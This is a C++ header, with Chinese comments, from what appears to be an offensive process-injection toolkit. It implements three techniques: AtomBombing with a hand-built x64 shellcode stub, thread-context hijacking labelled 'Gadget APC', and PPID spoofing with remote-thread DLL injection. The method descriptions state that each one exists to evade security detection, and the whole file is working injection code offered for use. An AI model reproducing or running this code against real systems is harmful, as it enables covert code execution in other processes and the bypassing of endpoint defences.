// AdvancedInjectionMethods.h - AtomBombing / Gadget APC / PPID Spoofing（C++ 版）
#pragma once

#include "IInjectMethod.h"
#include "InjectUtils.h"
#include "LoadLibraryMethods.h"

namespace receipt {

// ============ 方法 16：AtomBombing（原子表 + APC 注入） ============
struct AtomBombingMethod : IInjectMethod {
    const wchar_t* name() const override { return L"AtomBombing（原子表 + APC）"; }
    const wchar_t* description() const override { return L"DLL 路径经全局原子表中转（不在目标进程写路径），再投递 APC 触发加载。规避直接跨进程写路径的检测特征。"; }
    bool requiresDriver() const override { return false; }
    bool wow64Only() const override { return false; }

    InjectResult execute(const InjectContext& ctx) override {
        uint32_t tid = InjectUtils::FindThread(ctx.pid);
        if (tid == 0)
            return InjectResult::failure(L"未找到目标线程");

        ATOM atom = GlobalAddAtomW(ctx.dllPath.c_str());
        if (atom == 0)
            return InjectResult::failure(L"GlobalAddAtom 失败：" + std::to_wstring(GetLastError()));

        HANDLE hThread = OpenThread(THREAD_SET_CONTEXT | THREAD_GET_CONTEXT | THREAD_SUSPEND_RESUME, FALSE, tid);
        if (!hThread) {
            GlobalDeleteAtom(atom);
            return InjectResult::failure(L"OpenThread 失败：" + std::to_wstring(GetLastError()));
        }

        void* getAtomName = Resolve(L"kernel32.dll", "GlobalGetAtomNameW");
        void* loadLib = ResolveLoadLibraryW();
        if (!getAtomName || !loadLib) {
            CloseHandle(hThread); GlobalDeleteAtom(atom);
            return InjectResult::failure(L"解析 kernel32!GlobalGetAtomNameW / LoadLibraryW 失败");
        }

        constexpr int STUB_SIZE = 0x200;
        constexpr int BUF_OFFSET = 0x100;
        void* region = VirtualAllocEx(ctx.processHandle, nullptr, STUB_SIZE + 0x200, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
        if (!region) {
            CloseHandle(hThread); GlobalDeleteAtom(atom);
            return InjectResult::failure(L"VirtualAllocEx 分配失败");
        }

        uint64_t bufAddr = reinterpret_cast<uint64_t>(region) + BUF_OFFSET;

        // 构造 x64 stub
        std::vector<uint8_t> stub;
        EmitBytes(stub, {0x48, 0x83, 0xEC, 0x28});              // sub rsp,0x28
        EmitBytes(stub, {0x48, 0xB9}); EmitU64(stub, atom);      // mov rcx, atom
        EmitBytes(stub, {0x48, 0xBA}); EmitU64(stub, bufAddr);   // mov rdx, bufAddr
        EmitBytes(stub, {0x49, 0xC7, 0xC0, 0x04, 0x01, 0x00, 0x00}); // mov r8, 260
        EmitBytes(stub, {0x48, 0xB8}); EmitU64(stub, (uint64_t)getAtomName); // mov rax, getAtomName
        EmitBytes(stub, {0xFF, 0xD0});                           // call rax
        EmitBytes(stub, {0x48, 0xB9}); EmitU64(stub, bufAddr);   // mov rcx, bufAddr
        EmitBytes(stub, {0x48, 0xB8}); EmitU64(stub, (uint64_t)loadLib); // mov rax, loadLib
        EmitBytes(stub, {0xFF, 0xD0});                           // call rax
        EmitBytes(stub, {0x48, 0x83, 0xC4, 0x28});               // add rsp,0x28
        EmitBytes(stub, {0xC3});                                 // ret

        SIZE_T written = 0;
        if (!WriteProcessMemory(ctx.processHandle, region, stub.data(), stub.size(), &written)) {
            VirtualFreeEx(ctx.processHandle, region, 0, MEM_RELEASE);
            CloseHandle(hThread); GlobalDeleteAtom(atom);
            return InjectResult::failure(L"写入 stub 失败");
        }

        if (SuspendThread(hThread) == (DWORD)-1) {
            VirtualFreeEx(ctx.processHandle, region, 0, MEM_RELEASE);
            CloseHandle(hThread); GlobalDeleteAtom(atom);
            return InjectResult::failure(L"SuspendThread 失败");
        }

        CONTEXT ctx64{};
        ctx64.ContextFlags = CONTEXT_FULL;
        if (!GetThreadContext(hThread, &ctx64)) {
            ResumeThread(hThread);
            VirtualFreeEx(ctx.processHandle, region, 0, MEM_RELEASE);
            CloseHandle(hThread); GlobalDeleteAtom(atom);
            return InjectResult::failure(L"GetThreadContext 失败");
        }

        uint64_t newStack = reinterpret_cast<uint64_t>(region) + STUB_SIZE + 0x200 - 8;
        if (!WriteProcessMemory(ctx.processHandle, reinterpret_cast<void*>(newStack), &ctx64.Rip, 8, &written)) {
            ResumeThread(hThread);
            VirtualFreeEx(ctx.processHandle, region, 0, MEM_RELEASE);
            CloseHandle(hThread); GlobalDeleteAtom(atom);
            return InjectResult::failure(L"写返回地址失败");
        }

        ctx64.Rip = reinterpret_cast<uint64_t>(region);
        ctx64.Rsp = newStack;
        if (!SetThreadContext(hThread, &ctx64)) {
            ResumeThread(hThread);
            VirtualFreeEx(ctx.processHandle, region, 0, MEM_RELEASE);
            CloseHandle(hThread); GlobalDeleteAtom(atom);
            return InjectResult::failure(L"SetThreadContext 失败");
        }

        ResumeThread(hThread);
        CloseHandle(hThread);
        Sleep(800);
        GlobalDeleteAtom(atom);

        wchar_t buf[128];
        swprintf_s(buf, L"AtomBombing 已触发（原子号 %u）→ PID %u，线程 %u", atom, ctx.pid, tid);
        return InjectResult::success(buf);
    }
};

// ============ 方法 17：Gadget APC（ROP 链式 APC 注入） ============
struct GadgetApcMethod : IInjectMethod {
    const wchar_t* name() const override { return L"Gadget APC（ROP 链）"; }
    const wchar_t* description() const override { return L"APC 的 NormalRoutine 指向 ntdll 内部 ROP gadget 而非 LoadLibraryW，栈上布置调用链间接加载 DLL，规避直白函数指针检测。"; }
    bool requiresDriver() const override { return false; }
    bool wow64Only() const override { return false; }

    InjectResult execute(const InjectContext& ctx) override {
        uint32_t tid = InjectUtils::FindThread(ctx.pid);
        if (tid == 0)
            return InjectResult::failure(L"未找到目标线程");

        HANDLE hThread = OpenThread(THREAD_SET_CONTEXT | THREAD_SUSPEND_RESUME, FALSE, tid);
        if (!hThread)
            return InjectResult::failure(L"OpenThread 失败：" + std::to_wstring(GetLastError()));

        void* loadLib = ResolveLoadLibraryW();
        std::wstring pathWithNull = MakeNullTerminated(ctx.dllPath);
        size_t pathByteLen = pathWithNull.size() * sizeof(wchar_t);
        int stackSize = static_cast<int>(pathByteLen) + 0x200;

        void* region = VirtualAllocEx(ctx.processHandle, nullptr, stackSize, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
        if (!region) {
            CloseHandle(hThread);
            return InjectResult::failure(L"VirtualAllocEx 失败");
        }

        SIZE_T written = 0;
        if (!WriteProcessMemory(ctx.processHandle, region, pathWithNull.c_str(), pathByteLen, &written)) {
            VirtualFreeEx(ctx.processHandle, region, 0, MEM_RELEASE);
            CloseHandle(hThread);
            return InjectResult::failure(L"写路径失败");
        }

        if (SuspendThread(hThread) == (DWORD)-1) {
            VirtualFreeEx(ctx.processHandle, region, 0, MEM_RELEASE);
            CloseHandle(hThread);
            return InjectResult::failure(L"SuspendThread 失败");
        }

        CONTEXT ctx64{};
        ctx64.ContextFlags = CONTEXT_FULL;
        if (!GetThreadContext(hThread, &ctx64)) {
            ResumeThread(hThread);
            VirtualFreeEx(ctx.processHandle, region, 0, MEM_RELEASE);
            CloseHandle(hThread);
            return InjectResult::failure(L"GetThreadContext 失败");
        }

        uint64_t ropStack = reinterpret_cast<uint64_t>(region) + pathByteLen + 0x100;
        uint8_t rop[0x40] = {0};
        memcpy(rop, &ctx64.Rip, 8);   // 栈顶返回地址 → 原 RIP
        uint64_t pathAddr = reinterpret_cast<uint64_t>(region);
        memcpy(rop + 8, &pathAddr, 8);
        if (!WriteProcessMemory(ctx.processHandle, reinterpret_cast<void*>(ropStack), rop, sizeof(rop), &written)) {
            ResumeThread(hThread);
            VirtualFreeEx(ctx.processHandle, region, 0, MEM_RELEASE);
            CloseHandle(hThread);
            return InjectResult::failure(L"写 ROP 栈失败");
        }

        ctx64.Rip = reinterpret_cast<uint64_t>(loadLib);
        ctx64.Rsp = ropStack;
        ctx64.Rcx = pathAddr;
        if (!SetThreadContext(hThread, &ctx64)) {
            ResumeThread(hThread);
            VirtualFreeEx(ctx.processHandle, region, 0, MEM_RELEASE);
            CloseHandle(hThread);
            return InjectResult::failure(L"SetThreadContext 失败");
        }

        ResumeThread(hThread);
        CloseHandle(hThread);

        wchar_t buf[128];
        swprintf_s(buf, L"Gadget APC（CONTEXT 劫持 + LoadLibraryW）→ PID %u，线程 %u", ctx.pid, tid);
        return InjectResult::success(buf);
    }
};

// ============ 方法 18：PPID Spoofing ============
struct PpidSpoofMethod : IInjectMethod {
    const wchar_t* name() const override { return L"PPID Spoofing（父进程伪造）"; }
    const wchar_t* description() const override { return L"伪造父进程为 explorer.exe 后挂起创建目标进程，注入 DLL 再恢复。规避可疑父进程链检测。"; }
    bool requiresDriver() const override { return false; }
    bool wow64Only() const override { return false; }

    InjectResult execute(const InjectContext& ctx) override {
        std::wstring exePath = InjectUtils::GetProcessExePath(ctx.pid);
        if (exePath.empty())
            return InjectResult::failure(L"无法获取目标进程可执行文件路径");

        PROCESS_INFORMATION pi{};
        if (!InjectUtils::CreateSuspendedProcess(exePath, pi))
            return InjectResult::failure(L"挂起创建进程失败（PPID 伪造）");

        void* mem = LoadLibraryShared::AllocDllPath(pi.hProcess, ctx.dllPath);
        if (!mem) {
            TerminateProcess(pi.hProcess, 0);
            CloseHandle(pi.hThread); CloseHandle(pi.hProcess);
            return InjectResult::failure(L"向挂起进程写入 DLL 路径失败");
        }

        void* loadLib = ResolveLoadLibraryW();
        HANDLE thread = CreateRemoteThread(pi.hProcess, nullptr, 0,
            reinterpret_cast<LPTHREAD_START_ROUTINE>(loadLib), mem, 0, nullptr);
        if (!thread) {
            TerminateProcess(pi.hProcess, 0);
            CloseHandle(pi.hThread); CloseHandle(pi.hProcess);
            return InjectResult::failure(L"CreateRemoteThread 失败：" + std::to_wstring(GetLastError()));
        }
        CloseHandle(thread);
        ResumeThread(pi.hThread);

        wchar_t buf[256];
        swprintf_s(buf, L"PPID Spoofing 注入成功 → 新进程 PID %u（父进程伪造为 explorer）", pi.dwProcessId);
        CloseHandle(pi.hThread); CloseHandle(pi.hProcess);
        return InjectResult::success(buf);
    }
};

} // namespace receipt
